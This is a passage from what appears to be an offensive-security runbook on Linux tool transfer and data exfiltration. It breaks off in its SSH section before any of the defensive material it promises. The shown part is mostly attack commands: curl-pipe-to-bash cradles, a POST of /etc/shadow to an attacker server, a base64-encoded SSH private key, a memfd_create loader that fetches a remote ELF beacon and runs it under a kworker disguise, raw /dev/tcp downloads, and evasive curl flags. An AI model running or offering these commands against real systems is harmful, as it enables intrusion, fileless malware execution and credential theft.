---
title: "Linux Infiltration & Egress: Tactical File Transfer Methodologies"
aliases:
  - "Linux File Transfer Methods"
  - "Linux Payload Staging & Ingestion"
  - "Linux Egress & Ingress Tool Transfer"
  - "Fileless Linux Attacks & LOLBins"
tags:
  - offensive-security/linux-transfer
  - red-team/payload-staging
  - evasion/fileless-linux
  - blue-team/auditd-telemetry
  - blue-team/ebpf-hunting
  - purple-team/atomic-tests
  - mitre/t1105
  - mitre/t1048
  - mitre/t1059.004
  - linux/egress-bypass
color: "#ff0055"
icon: "🐧"
flame: "burning-red-inferno"
date_created: 2026-11-05
last_modified: 2026-11-05
status: Master Operations & Defense Runbook
classification: RESTRICTED // RED_TEAM_LEAD // PURPLE_OPS
summary: "Comprehensive dual-lens runbook analyzing Linux ingress/egress tool transfer, socketless Base64 TTY injection, living-off-the-land HTTP/S stagers, in-memory execution pipes, built-in Bash /dev/tcp primitives, auditd/SysmonOnLinux detection telemetry, and production Sigma rules."
---

<!-- BREADCRUMB TELEMETRY -->
<div style="font-family: var(--font-monospace); font-size: 11px; color: #4d6980; margin-bottom: 14px; letter-spacing: 0.5px; display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid rgba(0, 245, 255, 0.15); padding-bottom: 6px;">
  <div>
    [[Cyber Command Deck|The Codex]] / [[Offensive Security/Offensive Security|01 - Offensive Security]] / <span style="color: #ff0055; font-weight: bold;">Linux File Transfer</span>
  </div>
  <div style="display: flex; gap: 10px; font-size: 10px;">
    <span style="color: #ff0055; font-weight: 700;">[RED_TEAM: LINUX_STAGING]</span>
    <span style="color: #00f0ff; font-weight: 700;">[BLUE_TEAM: AUDITD_EBPF]</span>
    <span style="color: #b026ff; font-weight: 700;">[PURPLE_TEAM: ATOMIC_OPS]</span>
    <span style="color: #00ff66; font-weight: 700;">[SYSTEM: LINUX_KERNEL]</span>
  </div>
</div>

<!-- MISSION HUD HEADER -->
<div class="mission-header" style="border-top: 3px solid #ff0055; background: linear-gradient(180deg, rgba(255, 0, 85, 0.08) 0%, rgba(7, 11, 18, 0.95) 100%);">
  <div class="mission-top-strip">
    <span class="mission-id" style="color: #ff0055;">[STAGING_ENGINE // LINUX_DUAL_LENS v6.0]</span>
    <span class="mission-clearance" style="color: #00ff66; border-color: rgba(0, 255, 102, 0.4);">CLEARANCE: RED_TEAM_LEAD // SOC_LEAD</span>
  </div>
  <h1 class="mission-title">TACTICAL <span class="accent-crimson" style="color: #ff0055;">LINUX FILE TRANSFER</span> & <span class="accent-cyan">EGRESS BYPASS</span></h1>
  <div style="color: #8faec5; font-size: 13px; line-height: 1.6;">
    Dual-lens operational doctrine covering weaponized payload ingestion, living-off-the-land binaries (cURL, Wget, Python, PHP, Ruby), terminal stream injection, in-memory execution pipes, and native Bash <code>/dev/tcp</code> device operations on the offensive axis, balanced with kernel-level auditd tracking, Sysmon for Linux telemetry, production Sigma detection rules, and purple team emulation controls on the defensive axis.
  </div>
  
  <div class="mission-metrics-row" style="margin-top: 14px;">
    <div class="mission-metric">PRIMARY PROTOCOL: <strong style="color: #00f0ff;">HTTP/S / BASH /DEV/TCP / SSH-SCP / TTY PIPE</strong></div>
    <div class="mission-metric">DEFENSE BARRIER: <strong style="color: #ff0055;">APPARMOR, SELINUX, AUDITD, NOEXEC MOUNTS</strong></div>
    <div class="mission-metric">PURPLE VALIDATION: <strong style="color: #b026ff;">SYSMON-LINUX 1, 3, 11 // AUDITD SYSCALLS</strong></div>
  </div>
</div>

<!-- DUAL TELEMETRY SPLIT BADGE -->
<div style="display: grid; grid-template-columns: 1fr 1fr; gap: 14px; margin: 18px 0; font-family: var(--font-monospace);">
  <div style="background: rgba(255, 0, 85, 0.06); border: 1px solid rgba(255, 0, 85, 0.35); border-radius: 6px; padding: 12px 16px;">
    <div style="color: #ff0055; font-size: 11px; font-weight: 800; letter-spacing: 1px; margin-bottom: 4px;">🔴 SECTION 01 // RED TEAM OPERATIONS</div>
    <div style="font-size: 11px; color: #8faec5;">Socketless Base64 injection, multi-tool egress fallbacks, in-memory fileless execution, native Bash network redirection, and ad-hoc listener staging.</div>
  </div>
  <div style="background: rgba(0, 245, 255, 0.06); border: 1px solid rgba(0, 245, 255, 0.35); border-radius: 6px; padding: 12px 16px;">
    <div style="color: #00f0ff; font-size: 11px; font-weight: 800; letter-spacing: 1px; margin-bottom: 4px;">🔵 SECTION 02 // BLUE & PURPLE TEAM DEFENSE</div>
    <div style="font-size: 11px; color: #8faec5;">Auditd syscall monitoring, SysmonOnLinux EID tracking, eBPF process lineage, 5 production Sigma rules, and 8-point Atomic Red Team matrix.</div>
  </div>
</div>

---

## 🎯 Field Engagement Case Study: SQLi to Resilient Multi-Tier Ingress C2

> [!incident] Red Team Engagement Narrative & Threat Intelligence
> **Incident Genesis:** During a multi-server forensic investigation across nine production enterprise Linux web instances, six systems revealed persistent threat actor activity initiated via an unrestricted SQL Injection vulnerability. Upon exploiting the web tier, the adversary dropped a dynamic Bash stager engineered to download secondary C2 implants.
> 
> **Resilient Fallback Mechanism:** The adversary's staging script anticipated aggressive perimeter proxy filtering and stripped dependencies by attempting three sequential download protocols: **cURL** ➔ **Wget** ➔ **Python HTTP Client**, falling back gracefully until outbound HTTP/S connectivity was confirmed.

<!-- NON-MERMAID RESILIENT INGRESS PIPELINE -->
<div class="tactical-pipeline" style="margin: 20px 0;">
  <div class="pipeline-step" style="border-left: 3px solid #ff0055;">
    <div style="font-size: 10px; color: #4d6980; font-family: var(--font-monospace);">TIER 01 // PRIMARY INGRESS</div>
    <div style="font-weight: 700; color: #ff0055; margin-top: 4px;">cURL Staging</div>
    <div style="font-size: 11px; color: #8faec5; margin-top: 2px;">• <code>curl -o /tmp/payload</code><br>• Proxy-aware HTTP/S fetch</div>
  </div>
  <div class="pipeline-arrow" style="color: #ff0055; font-size: 18px; align-self: center;">➔</div>
  <div class="pipeline-step" style="border-left: 3px solid #ffd166;">
    <div style="font-size: 10px; color: #4d6980; font-family: var(--font-monospace);">TIER 02 // SECONDARY FALLBACK</div>
    <div style="font-weight: 700; color: #ffd166; margin-top: 4px;">Wget Tool Transfer</div>
    <div style="font-size: 11px; color: #8faec5; margin-top: 2px;">• <code>wget -O /tmp/payload</code><br>• Executes if curl is absent/blocked</div>
  </div>
  <div class="pipeline-arrow" style="color: #ffd166; font-size: 18px; align-self: center;">➔</div>
  <div class="pipeline-step" style="border-left: 3px solid #00f0ff;">
    <div style="font-size: 10px; color: #4d6980; font-family: var(--font-monospace);">TIER 03 // TERTIARY FALLBACK</div>
    <div style="font-weight: 700; color: #00f0ff; margin-top: 4px;">Python Socket / Urllib</div>
    <div style="font-size: 11px; color: #8faec5; margin-top: 2px;">• <code>urllib.request / requests</code><br>• Living-off-the-land interpreter</div>
  </div>
  <div class="pipeline-arrow" style="color: #00ff66; font-size: 18px; align-self: center;">➔</div>
  <div class="pipeline-step" style="border-left: 3px solid #00ff66;">
    <div style="font-size: 10px; color: #4d6980; font-family: var(--font-monospace);">TIER 04 // EXECUTION NEXUS</div>
    <div style="font-weight: 700; color: #00ff66; margin-top: 4px;">In-Memory Execution</div>
    <div style="font-size: 11px; color: #8faec5; margin-top: 2px;">• Pipe directly to <code>bash / python3</code><br>• Detonates into active C2 beacon</div>
  </div>
</div>

---

## 🧭 Adversary Decision Matrix: Linux Egress Constraints vs Transport Vector

<div class="decision-matrix" style="margin: 20px 0;">
  <div class="matrix-header" style="background: rgba(10, 16, 30, 0.95); border: 1px solid rgba(0, 245, 255, 0.3); border-radius: 8px 8px 0 0; padding: 12px 16px; font-family: var(--font-monospace); font-size: 12px; font-weight: bold; color: #00f0ff;">
    ⚡ LINUX PERIMETER RESTRICTION VS INGESTION VECTOR DECISION MATRIX
  </div>
  <table style="width: 100%; border-collapse: collapse; font-family: var(--font-monospace); font-size: 11px;">
    <thead>
      <tr style="background: rgba(0, 245, 255, 0.08); border-bottom: 2px solid rgba(0, 245, 255, 0.3); color: #e0f7f6;">
        <th style="padding: 10px; text-align: left;">PERIMETER CONSTRAINT</th>
        <th style="padding: 10px; text-align: left;">OPTIMAL VECTOR</th>
        <th style="padding: 10px; text-align: left;">ATTACKER STAGER</th>
        <th style="padding: 10px; text-align: left;">TARGET PRIMITIVE</th>
        <th style="padding: 10px; text-align: center;">OPSEC FOOTPRINT</th>
      </tr>
    </thead>
    <tbody>
      <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.05);">
        <td style="padding: 10px; color: #00ff66; font-weight: bold;">Unrestricted Outbound HTTP/S</td>
        <td style="padding: 10px;">cURL / Wget In-Memory Pipe</td>
        <td style="padding: 10px;"><code>python3 -m http.server 80</code></td>
        <td style="padding: 10px;"><code>curl http://ip/rev.sh | bash</code></td>
        <td style="padding: 10px; text-align: center;"><span style="color: #ffd166;">Medium (Web Proxy Logs)</span></td>
      </tr>
      <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.05); background: rgba(255, 255, 255, 0.02);">
        <td style="padding: 10px; color: #00f0ff; font-weight: bold;">SSH Egress Permitted (TCP 22)</td>
        <td style="padding: 10px;">Encrypted SCP Transport</td>
        <td style="padding: 10px;"><code>sshd</code> on Custom or Standard Port</td>
        <td style="padding: 10px;"><code>scp user@attacker:/tool /tmp/</code></td>
        <td style="padding: 10px; text-align: center;"><span style="color: #00ff66;">Low (Encrypted SSH Tunnel)</span></td>
      </tr>
      <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.05);">
        <td style="padding: 10px; color: #ff8800; font-weight: bold;">All Web Binaries Stripped</td>
        <td style="padding: 10px;">Bash Built-in <code>/dev/tcp</code></td>
        <td style="padding: 10px;">Raw Netcat / Web Listener</td>
        <td style="padding: 10px;"><code>exec 3<>/dev/tcp/IP/80</code></td>
        <td style="padding: 10px; text-align: center;"><span style="color: #00ff66;">High Stealth (Zero Binaries)</span></td>
      </tr>
      <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.05); background: rgba(255, 255, 255, 0.02);">
        <td style="padding: 10px; color: #ff0055; font-weight: bold;">Zero Network / Air-Gapped</td>
        <td style="padding: 10px;">Base64 Terminal Stream</td>
        <td style="padding: 10px;"><code>cat id_rsa | base64 -w 0</code></td>
        <td style="padding: 10px;"><code>echo '&lt;b64&gt;' | base64 -d &gt; file</code></td>
        <td style="padding: 10px; text-align: center;"><span style="color: #00ff66;">Zero Net Traffic (TTY Only)</span></td>
      </tr>
      <tr>
        <td style="padding: 10px; color: #b026ff; font-weight: bold;">Inbound Ingress Prohibited</td>
        <td style="padding: 10px;">HTTPS Multipart Web Upload</td>
        <td style="padding: 10px;">Python <code>uploadserver 443</code></td>
        <td style="padding: 10px;"><code>curl -X POST -F 'files=@/etc/shadow'</code></td>
        <td style="padding: 10px; text-align: center;"><span style="color: #ffd166;">Medium (Encrypted Outbound)</span></td>
      </tr>
    </tbody>
  </table>
</div>

---

# 🔴 SECTION 01: RED TEAM TACTICAL STAGING & OFFENSIVE EXECUTION

<div class="red-team-section">

<div class="hud-grid" style="margin: 18px 0;">
  <div class="hud-card" style="border-left: 3px solid #ff0055;">
    <div class="hud-label">AIR-GAPPED STAGING</div>
    <div class="hud-value" style="color: #ff0055; font-size: 13px;">BASE64 TTY PIPE</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">Zero Network Sockets // Terminal Only</div>
  </div>
  <div class="hud-card" style="border-left: 3px solid #00f0ff;">
    <div class="hud-label">LOTL WEB INGRESS</div>
    <div class="hud-value" style="color: #00f0ff; font-size: 13px;">CURL &amp; WGET</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">Proxy Spoofing &amp; Insecure Bypass</div>
  </div>
  <div class="hud-card" style="border-left: 3px solid #ffd166;">
    <div class="hud-label">MEMORY-ONLY EXECUTION</div>
    <div class="hud-value" style="color: #ffd166; font-size: 13px;">FILELESS PIPELINES</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;"><code>curl | bash</code> &amp; Ramdisk <code>/dev/shm</code></div>
  </div>
  <div class="hud-card" style="border-left: 3px solid #00ff66;">
    <div class="hud-label">ZERO-DEPENDENCY PIVOT</div>
    <div class="hud-value" style="color: #00ff66; font-size: 13px;">BASH /DEV/TCP</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">Kernel File Descriptor Redirection</div>
  </div>
</div>

---

## ⚡ Air-Gapped Terminal Stream Injection: Base64 Serialization & Byte-Level Hash Parity

When target Linux hosts reside inside deeply isolated network zones (e.g., jump boxes, database tiers, or OT enclaves) where all outbound network sockets are actively dropped by strict stateful firewalls, adversaries transfer files directly across an **existing interactive terminal shell**.

<!-- HOLOGRAPHIC BASE64 INJECTION CARD -->
<div class="holo-glass-container holo-amber-accent holo-grid-bg" style="margin: 18px 0;">
  <div class="holo-shimmer-top"></div>
  <div style="display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid rgba(255, 184, 0, 0.35); padding-bottom: 8px; margin-bottom: 12px;">
    <span style="color: #ffb800; font-weight: bold; font-size: 12px; letter-spacing: 0.5px;">📦 AIR-GAPPED TTY BASE64 SERIALIZATION PROTOCOL</span>
    <span class="holo-badge holo-badge-amber">ZERO SOCKETS OPENED</span>
  </div>
  <div style="display: grid; grid-template-columns: 1fr 1fr; gap: 12px; font-size: 11px;">
    <div class="holo-subpanel">
      <div style="color: #00ff66; font-weight: bold; margin-bottom: 4px;">SOURCE ENCODING (PWNBOX / ATTACKER)</div>
      <div style="color: #a5c5dc; line-height: 1.5;">
        Converts binary or sensitive files (e.g. private keys, exploit ELF binaries) into a single continuous stream without line wrapping (<code>-w 0</code>) to prevent buffer truncation.
      </div>
    </div>
    <div class="holo-subpanel">
      <div style="color: #00f0ff; font-weight: bold; margin-bottom: 4px;">DESTINATION REBUILD (COMPROMISED HOST)</div>
      <div style="color: #a5c5dc; line-height: 1.5;">
        Echoes the captured string stream into <code>base64 -d</code> to reconstruct the exact binary representation, validated via cryptographic MD5 hashing.
      </div>
    </div>
  </div>
</div>

### Step 1: Pre-Transfer Fingerprint & Stream Generation (Attacker Pwnbox)

> [!red-team] ATTACKER_STAGING // SOURCE FINGERPRINT & BASE64 SERIALIZATION
> ```bash
> # 1. Calculate authoritative source cryptographic checksum
> md5sum id_rsa
> # Output: 4e301756a07ded0a2dd6953abf015278  id_rsa
> 
> # 2. Encode to single-line continuous string with appended newline
> cat id_rsa | base64 -w 0; echo
> ```

> [!red-team] PAYLOAD_STREAM // CONTINUOUS ENCRYPTED BASE64 STRING
> ```text
> LS0tLS1CRUdJTiBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0KYjNCbGJuTnphQzFyWlhrdGRqRUFBQUFBQkc1dmJtVUFBQUFFYm05dVpRQUFBQUFBQUFBQkFBQUFsd0FBQUFkemMyZ3RjbgpOaEFBQUFBd0VBQVFBQUFJRUF6WjE0dzV1NU9laHR5SUJQSkg3Tm9Yai84YXNHRUcxcHpJbmtiN2hIMldRVGpMQWRYZE9kCno3YjJtd0tiSW56VmtTM1BUR3ZseGhDVkRRUmpBYzloQ3k1Q0duWnlLM3U2TjQ3RFhURFY0YUtkcXl0UTFUQXZZUHQwWm8KVWh2bEo5YUgxclgzVHUxM2FRWUNQTVdMc2JOV2tLWFJzSk11dTJONkJoRHVmQThhc0FBQUlRRGJXa3p3MjFwTThBQUFBSApjM05vTFhKellRQUFBSUVBeloxNHc1dTVPZWh0eUlCUEpIN05vWGovOGFzR0VHMXB6SW5rYjdoSDJXUVRqTEFkWGRPZHo3CmIybXdLYkluelZrUzNQVEd2bHhoQ1ZEUVJqQWM5aEN5NUNHblp5SzN1Nk40N0RYVERWNGFLZHF5dFExVEF2WVB0MFpvVWgKdmxKOWFIMXJYM1R1MTNhUVlDUE1XTHNiTldrS1hSc0pNdXUyTjZCaER1ZkE4YXNBQUFBREFRQUJBQUFBZ0NjQ28zRHBVSwpFdCtmWTZjY21JelZhL2NEL1hwTlRsRFZlaktkWVFib0ZPUFc5SjBxaUVoOEpyQWlxeXVlQTNNd1hTWFN3d3BHMkpvOTNPCllVSnNxQXB4NlBxbFF6K3hKNjZEdzl5RWF1RTA5OXpodEtpK0pvMkttVzJzVENkbm92Y3BiK3Q3S2lPcHlwYndFZ0dJWVkKZW9VT2hENVJyY2s5Q3J2TlFBem9BeEFBQUFRUUNGKzBtTXJraklXL09lc3lJRC9JQzJNRGNuNTI0S2NORUZ0NUk5b0ZJMApDcmdYNmNoSlNiVWJsVXFqVEx4NmIyblNmSlVWS3pUMXRCVk1tWEZ4Vit0K0FBQUFRUURzbGZwMnJzVTdtaVMyQnhXWjBNCjY2OEhxblp1SWc3WjVLUnFrK1hqWkdqbHVJMkxjalRKZEd4Z0VBanhuZEJqa0F0MExlOFphbUt5blV2aGU3ekkzL0FBQUEKUVFEZWZPSVFNZnQ0R1NtaERreWJtbG1IQXRkMUdYVitOQTRGNXQ0UExZYzZOYWRIc0JTWDJWN0liaFA1cS9yVm5tVHJRZApaUkVJTW84NzRMUkJrY0FqUlZBQUFBRkhCc1lXbHVkR1Y0ZEVCamVXSmxjbk53WVdObEFRSURCQVVHCi0tLS0tRU5EIE9QRU5TU0ggUFJJVkFURSBLRVktLS0tLQo=
> ```

### Step 2: Target Stream Decoding & Cryptographic Integrity Audit (Target Linux)

> [!red-team] TARGET_REBUILD // TERMINAL STREAM DECODING & MD5 VERIFICATION
> ```bash
> # 1. Decode stream directly into destination file on compromised host
> echo -n 'LS0tLS1CRUdJTiBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0KYjNCbGJuTnphQzFyWlhrdGRqRUFBQUFBQkc1dmJtVUFBQUFFYm05dVpRQUFBQUFBQUFBQkFBQUFsd0FBQUFkemMyZ3RjbgpOaEFBQUFBd0VBQVFBQUFJRUF6WjE0dzV1NU9laHR5SUJQSkg3Tm9Yai84YXNHRUcxcHpJbmtiN2hIMldRVGpMQWRYZE9kCno3YjJtd0tiSW56VmtTM1BUR3ZseGhDVkRRUmpBYzloQ3k1Q0duWnlLM3U2TjQ3RFhURFY0YUtkcXl0UTFUQXZZUHQwWm8KVWh2bEo5YUgxclgzVHUxM2FRWUNQTVdMc2JOV2tLWFJzSk11dTJONkJoRHVmQThhc0FBQUlRRGJXa3p3MjFwTThBQUFBSApjM05vTFhKellRQUFBSUVBeloxNHc1dTVPZWh0eUlCUEpIN05vWGovOGFzR0VHMXB6SW5rYjdoSDJXUVRqTEFkWGRPZHo3CmIybXdLYkluelZrUzNQVEd2bHhoQ1ZEUVJqQWM5aEN5NUNHblp5SzN1Nk40N0RYVERWNGFLZHF5dFExVEF2WVB0MFpvVWgKdmxKOWFIMXJYM1R1MTNhUVlDUE1XTHNiTldrS1hSc0pNdXUyTjZCaER1ZkE4YXNBQUFBREFRQUJBQUFBZ0NjQ28zRHBVSwpFdCtmWTZjY21JelZhL2NEL1hwTlRsRFZlaktkWVFib0ZPUFc5SjBxaUVoOEpyQWlxeXVlQTNNd1hTWFN3d3BHMkpvOTNPCllVSnNxQXB4NlBxbFF6K3hKNjZEdzl5RWF1RTA5OXpodEtpK0pvMkttVzJzVENkbm92Y3BiK3Q3S2lPcHlwYndFZ0dJWVkKZW9VT2hENVJyY2s5Q3J2TlFBem9BeEFBQUFRUUNGKzBtTXJraklXL09lc3lJRC9JQzJNRGNuNTI0S2NORUZ0NUk5b0ZJMApDcmdYNmNoSlNiVWJsVXFqVEx4NmIyblNmSlVWS3pUMXRCVk1tWEZ4Vit0K0FBQUFRUURzbGZwMnJzVTdtaVMyQnhXWjBNCjY2OEhxblp1SWc3WjVLUnFrK1hqWkdqbHVJMkxjalRKZEd4Z0VBanhuZEJqa0F0MExlOFphbUt5blV2aGU3ekkzL0FBQUEKUVFEZWZPSVFNZnQ0R1NtaERreWJtbG1IQXRkMUdYVitOQTRGNXQ0UExZYzZOYWRIc0JTWDJWN0liaFA1cS9yVm5tVHJRZApaUkVJTW84NzRMUkJrY0FqUlZBQUFBRkhCc1lXbHVkR1Y0ZEVCamVXSmxjbk53WVdObEFRSURCQVVHCi0tLS0tRU5EIE9QRU5TU0ggUFJJVkFURSBLRVktLS0tLQo=' | base64 -d > id_rsa
> 
> # 2. Confirm authoritative MD5 hash parity
> md5sum id_rsa
> # Output: 4e301756a07ded0a2dd6953abf015278  id_rsa
> 
> # 3. Restrict permissions to enable OpenSSH execution
> chmod 600 id_rsa
> ```

---

## ⚡ Living-off-the-Land Web Ingress: Wget & cURL Weaponization

`wget` and `curl` represent the most ubiquitous HTTP/S transfer utilities deployed on enterprise Linux distributions. Adversaries manipulate their command-line flags to customize destination paths, bypass SSL warnings, and spoof corporate browser user-agents.

<!-- HOLOGRAPHIC WEB INGRESS CONTAINER -->
<div class="holo-glass-container holo-blue-accent holo-grid-bg" style="margin: 18px 0;">
  <div class="holo-shimmer-top"></div>
  <div style="display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid rgba(0, 240, 255, 0.3); padding-bottom: 8px; margin-bottom: 12px;">
    <span style="color: #00f0ff; font-weight: bold; font-size: 12px;">🌐 LINUX WEB INGRESS: PARAMETER &amp; EVASION COMPARISON</span>
    <span class="holo-badge holo-badge-cyan">TRANSPORT: TCP 80 / 443</span>
  </div>
  <div style="display: grid; grid-template-columns: 1fr 1fr; gap: 12px; font-size: 11px;">
    <div class="holo-subpanel">
      <div style="color: #00ff66; font-weight: bold; margin-bottom: 4px;">WGET TRADECRAFT (GNU WGET)</div>
      <div style="color: #a5c5dc; line-height: 1.5;">
        • Output Path: <code>-O &lt;filepath&gt;</code> (Uppercase)<br>
        • Silent / Quiet: <code>-q</code> (Suppresses terminal banners)<br>
        • SSL Ignore: <code>--no-check-certificate</code><br>
        • In-Memory Stream: <code>-qO- &lt;url&gt;</code>
      </div>
    </div>
    <div class="holo-subpanel">
      <div style="color: #ffd700; font-weight: bold; margin-bottom: 4px;">CURL TRADECRAFT (LIBURL)</div>
      <div style="color: #a5c5dc; line-height: 1.5;">
        • Output Path: <code>-o &lt;filepath&gt;</code> (Lowercase)<br>
        • Silent Mode: <code>-s</code> / <code>-sS</code> (Silent but show errors)<br>
        • SSL Ignore: <code>-k</code> / <code>--insecure</code><br>
        • In-Memory Stream: Default stdout stream
      </div>
    </div>
  </div>
</div>

### Standard Disk Staging via Wget & cURL

> [!red-team] LOTL_DOWNLOAD // WGET & CURL DISK INGESTION
> ```bash
> # Download enumeration script to temporary staging path using wget
> wget https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh -O /tmp/LinEnum.sh
> 
> # Equivalent operation utilizing cURL
> curl -o /tmp/LinEnum.sh https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh
> 
> # Evasive variant: Silent, insecure SSL, and spoofed Enterprise Chrome User-Agent
> curl -s -k -A "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36" \
>      https://10.10.14.X:8443/linpeas.sh -o /dev/shm/.lp.sh
> ```

---

## ⚡ Fileless Memory-Only Ingestion & Execution Pipelines

Writing offensive scripts or exploit payloads to standard disk partitions (e.g. `/tmp`, `/var/tmp`, `/home`) exposes artifacts to disk-based antivirus scanners, file integrity monitoring (FIM), and incident response dead-box forensics. Linux Unix pipes (`|`) allow direct execution from process memory.

<!-- HOLOGRAPHIC FILELESS EXECUTION PIPELINE -->
<div class="holo-glass-container holo-red-accent holo-grid-bg" style="margin: 18px 0;">
  <div class="holo-shimmer-top"></div>
  <div style="display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid rgba(255, 0, 85, 0.35); padding-bottom: 8px; margin-bottom: 12px;">
    <span style="color: #ff0055; font-weight: bold; font-size: 12px;">⚡ FILELESS MEMORY PIPELINE &amp; RAMDISK DETONATION</span>
    <span class="holo-badge holo-badge-red">ZERO DISK TOUCH</span>
  </div>
  <div style="display: grid; grid-template-columns: repeat(3, 1fr); gap: 10px; font-size: 11px;">
    <div class="holo-subpanel">
      <div style="color: #00f0ff; font-weight: bold;">PIPE TO SHELL</div>
      <div style="color: #a5c5dc; margin-top: 4px;"><code>curl &lt;url&gt; | bash</code> streams script text directly into the bash process stdin.</div>
    </div>
    <div class="holo-subpanel">
      <div style="color: #ffd700; font-weight: bold;">PIPE TO INTERPRETER</div>
      <div style="color: #a5c5dc; margin-top: 4px;"><code>wget -qO- &lt;url&gt; | python3</code> executes remote Python bytecode without caching to disk.</div>
    </div>
    <div class="holo-subpanel">
      <div style="color: #00ff66; font-weight: bold;">RAMDISK /DEV/SHM</div>
      <div style="color: #a5c5dc; margin-top: 4px;">Shared memory (tmpfs) partition stored purely in volatile RAM; lost on reboot.</div>
    </div>
  </div>
</div>

### Direct Stream Piping to Shell & Language Interpreters

> [!red-team] FILELESS_STREAM // IN-MEMORY BASH & PYTHON EXECUTION CRADLES
> ```bash
> # 1. Direct Bash Memory Pipe (LinEnum Privilege Escalation Enumeration)
> curl -s https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh | bash
> 
> # 2. Direct Python Memory Pipe (Silent wget streaming to Python3)
> wget -qO- https://raw.githubusercontent.com/juliourena/plaintext/master/Scripts/helloworld.py | python3
> 
> # 3. Advanced Memory Execution: Python Interactive Shellcode Loader
> curl -s http://10.10.14.X:8000/stage2.py | python3 - --arg1 --stealth
> ```

### Advanced In-Memory Execution: Anonymous File Descriptors (`memfd_create`)
When binary ELF executables (such as compiled exploits or C2 agents) must be executed without touching physical storage, adversaries allocate anonymous memory file descriptors using `memfd_create`:

> [!red-team] MEMFD_EXECUTION // ANONYMOUS MEMORY DESCRIPTOR DETONATION
> ```bash
> # Stream remote ELF directly into an in-memory anonymous file descriptor and execute via /proc
> python3 -c '
> import urllib.request, os, ctypes
> libc = ctypes.CDLL(None)
> # SYS_memfd_create = 319 on x86_64
> fd = libc.syscall(319, b"kworker_agent", 1)
> response = urllib.request.urlopen("http://10.10.14.X:8000/beacon.elf")
> os.write(fd, response.read())
> os.execv(f"/proc/self/fd/{fd}", ["kworker/0:1"])
> '
> ```

---

## ⚡ Zero-Dependency Low-Level Ingress: Native Bash `/dev/tcp` Network Sockets

In hardened environments, system administrators frequently strip `curl`, `wget`, `nc`, `socat`, and Python. If **GNU Bash** (version 2.04+ compiled with `--enable-net-redirections`) is present, adversaries utilize the kernel-level pseudo-device `/dev/tcp/IP/PORT` to establish raw TCP sockets.

<!-- HOLOGRAPHIC BASH DEV/TCP ARCHITECTURE -->
<div class="holo-glass-container holo-green-accent holo-grid-bg" style="margin: 18px 0;">
  <div class="holo-shimmer-top"></div>
  <div style="display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid rgba(0, 255, 102, 0.35); padding-bottom: 8px; margin-bottom: 12px;">
    <span style="color: #00ff66; font-weight: bold; font-size: 12px;">🔌 NATIVE BASH /DEV/TCP FILE DESCRIPTOR PIPELINE</span>
    <span class="holo-badge holo-badge-emerald">ZERO EXTERNAL TOOLS</span>
  </div>
  <div style="display: grid; grid-template-columns: 1fr 1fr; gap: 12px; font-size: 11px;">
    <div class="holo-subpanel">
      <div style="color: #00f0ff; font-weight: bold; margin-bottom: 4px;">PSEUDO-DEVICE MECHANISM</div>
      <div style="color: #a5c5dc; line-height: 1.5;">
        Bash internally intercepts references to <code>/dev/tcp/HOST/PORT</code> and instantiates a standard BSD socket connection without spawning any external binary.
      </div>
    </div>
    <div class="holo-subpanel">
      <div style="color: #ffd700; font-weight: bold; margin-bottom: 4px;">BIDIRECTIONAL FILE DESCRIPTOR (FD 3)</div>
      <div style="color: #a5c5dc; line-height: 1.5;">
        The <code>exec 3&lt;&gt;/dev/tcp/...</code> directive assigns Read/Write operations to file descriptor 3, allowing manual HTTP request transmission and response capture.
      </div>
    </div>
  </div>
</div>

### Interactive Execution Protocol: HTTP GET via File Descriptor Redirection

> [!red-team] BASH_TCP_INGRESS // MANUAL HTTP GET REQUEST OVER FILE DESCRIPTOR 3
> ```bash
> # 1. Bind file descriptor 3 to remote web server TCP socket
> exec 3<>/dev/tcp/10.10.14.X/80
> 
> # 2. Transmit HTTP 1.1 GET request headers through file descriptor 3
> echo -e "GET /LinEnum.sh HTTP/1.1\r\nHost: 10.10.14.X\r\nConnection: close\r\n\r\n" >&3
> 
> # 3. Read and carve the incoming response payload into local script
> cat <&3 > /tmp/LinEnum.sh
> 
> # 4. Close file descriptor 3 to purge kernel socket handle
> exec 3<&-
> exec 3>&-
> ```

---

## ⚡ Encrypted File Transport: SSH & SCP Remote Synchronization

Corporate network boundaries that strictly forbid outbound web traffic frequently allow **SSH (TCP Port 22)** for administrative remote management. Adversaries use `scp` (Secure Copy) to transfer tools and exfiltrate data across encrypted SSH channels.

<!-- HOLOGRAPHIC SSH TRANSPORT CARD -->
<div class="holo-glass-container holo-purple-accent holo-grid-bg" style="margin: 18px 0;">
  <div class="holo-shimmer-top"></div>
  <div style="display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid rgba(176, 38, 255, 0.4); padding-bottom: 8px; margin-bottom: 12px;">
    <span style="color: #b026ff; font-weight: bold; font-size: 12px;">🔒 SECURE SHELL ENCRYPTED TRANSPORT // TCP 22</span>
    <span class="holo-badge holo-badge-purple">ENCRYPTED TUNNEL</span>
  </div>
  <div style="display: grid; grid-template-columns: 1fr 1fr; gap: 12px; font-size: 11px;">
    <div class="holo-subpanel">
      <div style="color: #00f0ff; font-weight: bold;">ATTACK HOST PREPARATION</div>
      <div style="color: #a5c5dc; margin-top: 4px;">Launch an isolated SSH server daemon with an ephemeral, unprivileged staging user to safeguard master attacker credentials.</div>
    </div>
    <div class="holo-subpanel">
      <div style="color: #00ff66; font-weight: bold;">TARGET CLIENT RETRIEVAL</div>
